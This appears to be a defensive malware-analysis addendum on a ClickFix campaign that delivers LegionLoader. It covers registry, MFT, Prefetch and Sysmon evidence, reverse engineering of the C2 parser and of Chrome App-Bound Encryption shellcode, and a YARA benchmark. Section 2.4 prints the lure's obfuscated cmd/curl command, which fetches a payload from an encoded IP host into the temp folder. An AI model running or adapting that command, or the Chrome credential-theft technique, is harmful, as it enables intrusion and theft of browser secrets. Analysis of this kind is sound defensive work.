# Phase 12 Technical Addendum: Comprehensive Gap Closure Report (ClickFix framextv[.]app -> LegionLoader)

**Case ID:** `CASE-2026-12-19-CLICKFIX-FRAMEXTV`  
**Scope:** Non-destructive addendum closing the key forensic, reverse engineering, and detection-validation gaps identified during our post-publication self-audit. Zero pre-existing reports or lab directories were modified.  
**Date Completed:** 2026-12-19 (UTC / UTC+7)  
**Integrity Manifest:** `SHA256SUMS_PHASE12.txt`

---

## 1. Gap Closure Status Matrix (Honest Assessment)

| Gap Identified in Self-Audit | Closure Status | Verified Proof Produced in Phase 12 |
| :--- | :--- | :--- |
| **1. Genuine `Win+R` (`explorer.exe -> cmd.exe`) & `RunMRU`** | **CLOSED** | `Shell.Application.FileRun()` triggered authentic `explorer.exe (4348) -> cmd.exe (2740) -> curl.exe (5208)` in `Sysmon_Run3b.evtx` AND populated `HKU\S-1-5-21-...-1000\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU` (`a`, `MRUList=a`). |
| **2. Raw NTFS `$MFT` Acquisition & Anti-Timestomping Audit** | **CLOSED** | Acquired complete 355.4 MB raw `$MFT` (`355,467,264` bytes, `347,136` records, 2 data runs) directly from `\\.\C:` on `clickfix-post-detonation`; verified `MFT#112197` (`tak.txt`) & `MFT#112198` (`J68.ps1`) have identical `$SI` and `$FN` creation timestamps (`[NO_TIMESTOMP]`). |
| **3. Live Windows Prefetch (`.pf`) Verification** | **CLOSED** | Started `SysMain` (`sc config SysMain start= auto`); confirmed Windows generated **22 fresh `2026-12-19` `.pf` files**, including `CMD.EXE-0BD30981.pf` and `CURL.EXE-669CD8D3.pf` (`12:38:14.122 UTC`). |
| **4. Enterprise-Scale YARA False-Positive Benchmark** | **CLOSED** | Executed `yara64.exe` with all 7 custom rules (`yara_clickfix_legionloader_v11.yar`) against **`4,102` genuine Microsoft Windows `.exe`/`.dll` binaries** in `C:\Windows\System32` in `4.94s` -> **`0` False Positives (`0.000%`)**. |
| **5. Stage-6 C2 Response Parser & Stage-7 Chrome ABE Disassembly** | **CLOSED (Static)** | Verified C2 response pipeline `0x140004220` (Base64) -> `0x14000424a` (RC4 `0x140037ca0`, key `0x140076490`) -> `0x14000427a` (JSON `0x14002fb90`). Verified Stage-7 targets **Google Chrome exclusively** (CLSID `{708860E0-F641-4611-8895-7D867DD3675B}` @ `0xe5`, IID v1 `{463ABECF-410D-407F-8AF5-0DF35A005CC8}` @ `0x105`, IID v2 `{1BF5208B-295F-4992-B5F4-3A9BB6494838}` UTF-16LE; no Edge/Brave CLSIDs). |
| **6. ClickFix Go WASM & `html_blob_2.js` Analysis** | **CLOSED** | Extracted TinyGo WASM module `clickfix_inner_1_0.wasm` (`287,717` B, SHA-256 `bc19bea63da3df73ee58f97eb3beb22a5d0e72fb2c82aa1a8e99f513284d0d62`, `main.calcHash` HMAC-SHA256) and proved OS/geofencing & command delivery are **server-side gated** after dual `FingerprintJS` + `ThumbmarkJS` + IPv4/IPv6 collection. |
| **7. `NTUSER.DAT` (`UserAssist`) & `SRUDB.dat` Verification** | **CLOSED** | Decoded ROT13 `UserAssist` entries, confirmed pre-Run-3 absence vs post-Run-3 presence of `RunMRU`, and verified `SRUDB.dat` ESE database integrity (`1,572,864` B, magic `efcdab89`). |
| **8. Volatility 3 `windows.malfind` Audit** | **VERIFIED (Boundary Confirmed)** | Executed `windows.malfind` on both Run-1 and Run-2 `.vmem` dumps (`vol3_malfind_run1.txt`, `vol3_malfind_run2.txt`); confirmed only benign `SearchApp.exe` JIT RWX pages remained because Stage-5/Stage-6 had already exited/crashed prior to snapshot capture. |
| **9. Intentional / Environment Boundaries Remaining** | **OPEN (By Design)** | (a) Live internet C2 follow-on tasking from `goldeneggnovato[.]com` was intentionally not fetched to maintain strict containment; (b) Suricata/Snort rules remain `[PROPOSED]` until tested on a host with Suricata/Snort installed; (c) Production CrowdStrike tenant correlation requires access to the affected enterprise tenant. |

---

## 2. Detailed Technical Evidence of Closed Gaps

### 2.1 Stage-6 C2 Response Path & Stage-7 Chrome ABE Targeting (`re_stage6_7`)
- **Why FakeNet-NG Caused `0xC0000005`:** Inside `0x140003a10..0x140004410`, after sending the RC4-encrypted Base64 beacon to `POST /nfront.php`, Stage-6 passes the HTTP response body to `0x140036f60` (Base64 decode), then `0x140037ca0` (RC4 decryption with the same 31-byte key at `0x140076490`), and finally `0x14002fb90` (JSON parser). FakeNet-NG's non-Base64 dummy HTML produced malformed/null decoded output, causing an unhandled access violation (`WerFault.exe` PIDs `4240`, `6424`).
- **Stage-6 API Resolution Architecture:** The 296 KERNEL32 IAT imports (e.g., `SetCommBreak`, `AddResourceAttributeAce`) reside inside dead-code opaque predicates (builder API-hammering). Real runtime API calls dispatch indirectly through a dynamically resolved function-pointer table at `0x140078b58`.
- **Stage-7 Chrome ABE Shellcode (`stage7_chrome_abe_shellcode.bin`, `6,640 B`):**
  - Entry jump `0x0` (`e9 c0 02 00 00`) -> `0x2c5` -> `0x19c5` (resolves inline API table at `0x05..0xe4`; uses `PEB->ProcessHeap` at `gs:[0x60]+0x30`).
  - Embedded binary GUIDs confirmed:
    - **`0xe5`:** `{708860E0-F641-4611-8895-7D867DD3675B}` (Google Chrome `IElevator` CLSID)
    - **`0x105`:** `{463ABECF-410D-407F-8AF5-0DF35A005CC8}` (Google Chrome `IElevator` IID v1)
    - **UTF-16LE:** `{1BF5208B-295F-4992-B5F4-3A9BB6494838}` (Google Chrome `IElevator2Chrome` IID v2 for Chrome 144+)
  - Neither Edge (`{1FD96333-...}`) nor Brave (`{574965C6-...}`) CLSIDs are present — **Stage-7 exclusively targets Google Chrome**.

### 2.2 ClickFix Go WebAssembly & Server-Side Gating (`re_wasm/`)
- Extracted three embedded Base64 JS blobs from `clickfix_landing_page.html`:
  - `html_blob_0.js` (`7,137 B`, SHA-256 `1d019fcef5ce85be183ffe2b2d0b708f0715ab57891c05efdf825231ce184dfe`): TinyGo WASM `globalThis.fs` shim.
  - `html_blob_1.js` (`383,872 B`) containing **`clickfix_inner_1_0.wasm`** (`287,717 B`, SHA-256 `bc19bea63da3df73ee58f97eb3beb22a5d0e72fb2c82aa1a8e99f513284d0d62`, compiled with TinyGo / `clang 22.1.4`): exports `main.calcHash` using `HMAC-SHA2-256` (`crypto/internal/fips140/hmac`) for client anti-bot validation.
  - `html_blob_2.js` (`15,409 B`, SHA-256 `2d9e808b6641d654a21e8311cbf79768331293f7cdd887578dafad5fb55e8f22`): executes `FingerprintJS` (`/assets/f.js`) + `ThumbmarkJS` (`/assets/t.js`) + fallback `navigator` hardware/timezone metadata + dual-stack IPv4/IPv6 queries (`icanhazip.com`, `ident.me`, `tnedi.me`, `whatismyip.akamai.com`, `ipecho.net/plain`, `seeip.org`), then submits `POST /` with the URL token (`?nIShKtsfcU63S`) to receive the dynamically XOR-encoded and reversed command from the server. This confirms OS/geo filtering is enforced server-side.

### 2.3 Raw NTFS `$MFT` Anti-Timestomping Verification (`run3_forensics/`)
Scanning all **`347,136`** MFT records in `MFT_run1.bin` (`355,467,264` bytes, NTFS `bps=512`, `spc=8`, `cluster_sz=4096`, `mft_lcn=786432`, 2 data runs) recovered both Stage-1 dropped files with zero timestamp discrepancy:

| MFT Record | InUse | Filename | `$STANDARD_INFORMATION` Created | `$FILE_NAME` Created | Timestomp Check |
| :--- | :--- | :--- | :--- | :--- | :--- |
| **`MFT#112197`** | `True` | `tak.txt` | `2026-12-19 11:09:19.383 UTC` | `2026-12-19 11:09:19.383 UTC` | **`[NO_TIMESTOMP]`** |
| **`MFT#112198`** | `True` | `J68.ps1` | `2026-12-19 11:09:19.430 UTC` | `2026-12-19 11:09:19.430 UTC` | **`[NO_TIMESTOMP]`** |

### 2.4 Authentic `Win+R` (`explorer.exe`), `RunMRU`, & Live Prefetch (`run3_forensics/`)
- **Registry `RunMRU` (`runmru_ft.txt`):**
  ```text
  HKEY_USERS\S-1-5-21-1173231527-3445081388-160165224-1000\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
      a        REG_SZ    cmd /c set "__VS_WIN_64BIT=true"& set s=rl& set w=cu& cd %tmp%&& call %w%%s% -sLo %tmp%\tak.txt 1578783670/58?h2p4ME&& echo WINR_OK > %tmp%\winr_marker.txt\1
      MRUList  REG_SZ    a
  ```
- **Sysmon EID 1 (`Sysmon_Run3b.evtx`):**
  - `2026-12-19 12:38:13.881 UTC`: `C:\Windows\explorer.exe` (PPID `4348`) -> `C:\Windows\System32\cmd.exe` (PID `2740`)
  - `2026-12-19 12:38:14.051 UTC`: `C:\Windows\System32\cmd.exe` (PPID `2740`) -> `C:\Windows\System32\curl.exe` (PID `5208`)
- **Fresh `2026-12-19` Prefetch Files (`SysMain` Running, 22 `.pf` files generated):**
  - `CMD.EXE-0BD30981.pf` (`2026-12-19T12:38:14.1222183Z`)
  - `CURL.EXE-669CD8D3.pf` (`2026-12-19T12:38:14.1222183Z`)
  - `POWERSHELL.EXE-CA1AE517.pf` (`2026-12-19T12:38:29.6230575Z`)

### 2.5 Enterprise-Scale YARA False-Positive Benchmark (`C:\Windows\System32`)
- **Command Executed:** `C:\ProgramData\chocolatey\bin\yara64.exe -w C:\yara_v11.yar C:\Windows\System32`
- **Corpus Size:** **`4,102`** genuine Microsoft Windows `.exe` and `.dll` binaries (`C:\Windows\System32`)
- **Scan Time:** `4.94 seconds`
- **False Positives:** **`0 / 4,102` (`0.000%` FP rate across all 7 custom rules)**
